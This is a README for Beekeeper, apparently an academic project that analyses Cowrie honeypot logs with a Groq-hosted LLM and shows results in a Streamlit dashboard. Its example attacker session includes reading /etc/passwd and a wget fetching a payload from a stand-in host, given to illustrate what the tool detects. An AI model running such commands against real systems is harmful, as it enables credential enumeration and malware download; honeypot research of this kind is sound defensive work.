#  Beekeeper — Intelligent Honeypot Analysis Framework

Beekeeper is an intelligent honeypot analysis framework designed to analyze honeypot interactions, identify attacker behavior, and generate security insights using **Large Language Models (LLMs)**.

The framework combines **Cowrie**, **Groq LLM**, and **Streamlit** to collect and analyze attacker interactions in a controlled honeypot environment.

##  Project Objective

Traditional honeypots generate valuable logs from attacker interactions, but manually analyzing these logs can be time-consuming.

Beekeeper aims to assist security researchers by:

- Collecting honeypot interaction data
- Analyzing attacker commands and behavior
- Identifying suspicious activities and attack patterns
- Using an LLM to interpret interaction data
- Providing recommendations for improving honeypot realism and functionality
- Presenting analysis through an interactive dashboard

##  Architecture

```text
                    ┌─────────────────────┐
                    │      Attacker       │
                    └──────────┬──────────┘
                               │
                               ▼
                    ┌─────────────────────┐
                    │   Cowrie Honeypot   │
                    │   SSH / Telnet      │
                    └──────────┬──────────┘
                               │
                               ▼
                    ┌─────────────────────┐
                    │   Interaction Logs  │
                    │ Commands / Sessions │
                    └──────────┬──────────┘
                               │
                               ▼
                    ┌─────────────────────┐
                    │  Log Processing &   │
                    │ Static Validation   │
                    └──────────┬──────────┘
                               │
                               ▼
                    ┌─────────────────────┐
                    │      Groq LLM       │
                    │ Behavioral Analysis │
                    └──────────┬──────────┘
                               │
                               ▼
                    ┌─────────────────────┐
                    │ Security Insights & │
                    │ Recommendations     │
                    └──────────┬──────────┘
                               │
                               ▼
                    ┌─────────────────────┐
                    │ Streamlit Dashboard │
                    └─────────────────────┘
```

##  Key Features

### Honeypot Interaction Monitoring

Beekeeper uses Cowrie to capture attacker interactions in a controlled environment, including:

- SSH/Telnet sessions
- Login attempts
- Commands executed by attackers
- Session activity
- Interaction logs

### Static Validation

Collected honeypot data is processed and validated before analysis to ensure that relevant interaction information can be analyzed effectively.

### LLM-Based Security Analysis

Beekeeper uses a Groq-hosted LLM to interpret honeypot interaction data and provide contextual insights into attacker activity.

The analysis can help identify:

- Reconnaissance activity
- Suspicious commands
- Potential attack techniques
- Attacker objectives
- Behavioral patterns
- Honeypot weaknesses

### Behavioral Analysis

The framework analyzes attacker interaction sequences to understand how attackers interact with the honeypot and identify recurring behaviors.

### Security Recommendations

Based on the analyzed interactions, Beekeeper can provide recommendations for improving:

- Honeypot realism
- Honeypot functionality
- Logging
- Attack scenarios
- Monitoring capabilities
- Threat intelligence collection

### Interactive Dashboard

A Streamlit dashboard provides an interface for viewing and interacting with the generated security analysis.

---

##  Technology Stack

| Technology | Purpose |
|---|---|
| Python | Core development |
| Cowrie | SSH/Telnet honeypot |
| Docker | Honeypot deployment |
| Groq API | LLM-based analysis |
| Streamlit | Interactive dashboard |
| Machine Learning / Data Analytics | Behavioral analysis |

---
##  Prerequisites

Before running Beekeeper, make sure the following are installed and configured:

- **Python 3.x**
- **Docker Desktop**
- **Docker Compose** (included with modern Docker Desktop installations)
- **Git**
- A **Groq API key**

### Docker Requirement

Beekeeper uses Docker to deploy and run the honeypot target environment. **Docker Desktop must be installed and running before starting the project.**

You can verify your Docker installation with:

```powershell
docker --version
docker compose version
```

You should see the installed Docker and Docker Compose versions.

If Docker is not installed, install **Docker Desktop** for your operating system before continuing with the setup.

#  Setup & Installation

## 1. Clone the Repository

```bash
git clone https://github.com/YOUR_USERNAME/beekeeper.git
cd beekeeper
```

## 2. Install Requirements

Make sure you have the required dependencies installed for the project.

For Python dependencies:

```bash
pip install -r requirements.txt
```

Make sure **Docker Desktop** is installed and running before starting the honeypot.

---

## 3. Configure Groq API Key

The project requires a Groq API key for LLM-based analysis.

In **PowerShell**, set the API key using:

```powershell
$env:GROQ_API_KEY="YOUR_GROQ_API_KEY"
```

Replace `YOUR_GROQ_API_KEY` with your actual API key.

> ⚠️ Never commit your API key to GitHub.

Do **not** put the actual key directly inside the README.

---

## 4. Start the Honeypot

Start the Docker-based honeypot environment:

```powershell
docker compose -f targets/docker-compose.yml up -d
```

This starts the required honeypot target containers in detached mode.

You can check the running containers using:

```powershell
docker ps
```

---

## 5. Run the Main Analysis

From the project root directory:

```powershell
python main.py
```

This runs the main Beekeeper analysis pipeline.

---

## 6. Start the Dashboard

Launch the Streamlit interface:

```powershell
streamlit run dashboard.py
```

Streamlit will provide a local URL where you can access the Beekeeper dashboard.

Typically:

```text
http://localhost:8501
```

---

#  Complete Execution Flow

After cloning and installing the project, the main execution sequence is:

```powershell
$env:GROQ_API_KEY="YOUR_GROQ_API_KEY"

docker compose -f targets/docker-compose.yml up -d

python main.py

streamlit run dashboard.py
```

### Workflow

```text
Configure Groq API
       ↓
Start Docker Honeypot
       ↓
Capture Attacker Interactions
       ↓
Collect & Process Logs
       ↓
Run Beekeeper Analysis
       ↓
LLM-Based Behavioral Analysis
       ↓
Generate Security Insights
       ↓
Launch Streamlit Dashboard
       ↓
View Results
```

---

#  Example Interaction

An attacker may perform commands such as:

```text
$ whoami
$ uname -a
$ ls
$ cat /etc/passwd
$ wget http://example.com/payload
```

Beekeeper can analyze the interaction sequence and identify potential activities such as:

- System reconnaissance
- System information gathering
- File and credential enumeration
- Potential payload retrieval
- Suspicious command execution

The LLM then provides contextual analysis and recommendations based on the collected interaction data.

---

#  Role of the LLM

The LLM acts as an **analysis and interpretation component**.

```text
Raw Honeypot Logs
        ↓
Interaction Data
        ↓
Data Processing
        ↓
Groq LLM
        ↓
Behavioral Analysis
        ↓
Security Insights
        ↓
Recommendations
```

The LLM does **not automatically execute defensive actions** on the system.

---

#  Project Structure

```text
Beekeeper/
│
├── README.md
├── requirements.txt
├── .gitignore
│
├── main.py
├── dashboard.py
│
├── targets/
│   └── docker-compose.yml
│
├── analysis/
│   └── ...
│
├── data/
│   └── ...
│
└── ...
```

> Update the structure above if your actual repository uses different folders or files.

---

#  Security Considerations

Beekeeper is designed for controlled cybersecurity research and educational environments.

When deploying the project:

- Use an isolated environment
- Do not expose sensitive systems
- Never commit API keys
- Do not store real credentials
- Monitor network activity
- Restrict honeypot access where appropriate

For example:

```powershell
$env:GROQ_API_KEY="YOUR_GROQ_API_KEY"
```

The actual API key should **never** be pushed to GitHub.

Add sensitive files and credentials to `.gitignore` where appropriate.

---

#  Future Enhancements

Potential future improvements include:

- Automated attack classification
- MITRE ATT&CK technique mapping
- Advanced behavioral profiling
- Threat intelligence integration
- Historical attack trend analysis
- Machine-learning-based anomaly detection
- Additional honeypot support
- Automated security report generation
- Multi-session attack correlation

---

#  Academic Context

Beekeeper is a cybersecurity research project focused on **honeypot analysis, attacker behavior, threat intelligence, and LLM-assisted security analysis**.

The project explores how Large Language Models can assist security researchers in interpreting honeypot interaction data and generating useful recommendations for improving honeypot environments.

---

#  References

1. Ilg et al., *Beekeeper: ...*, IEEE Access, 2025.  
   DOI: `10.1109/ACCESS.2025.3613118`

2. Otal and Canbaz, *LLM Honeypot: ...*, IEEE CNS, 2024.  
   DOI: `10.1109/CNS62487.2024.10735607`

3. Singh et al., ELEXCOM 2025.  
   DOI: `10.1109/ELEXCOM67950.2025.11451325`

---

#  Author

**Sadhwik Vullenga**

GitHub: `https://github.com/sadhwik2462`

LinkedIn: `https://linkedin.com/in/sadhwik-vullenga`

---

# ⚠️ Disclaimer

Beekeeper is intended for **educational, research, and authorized cybersecurity testing purposes only**.

Do not deploy the honeypot or analyze systems without proper authorization.
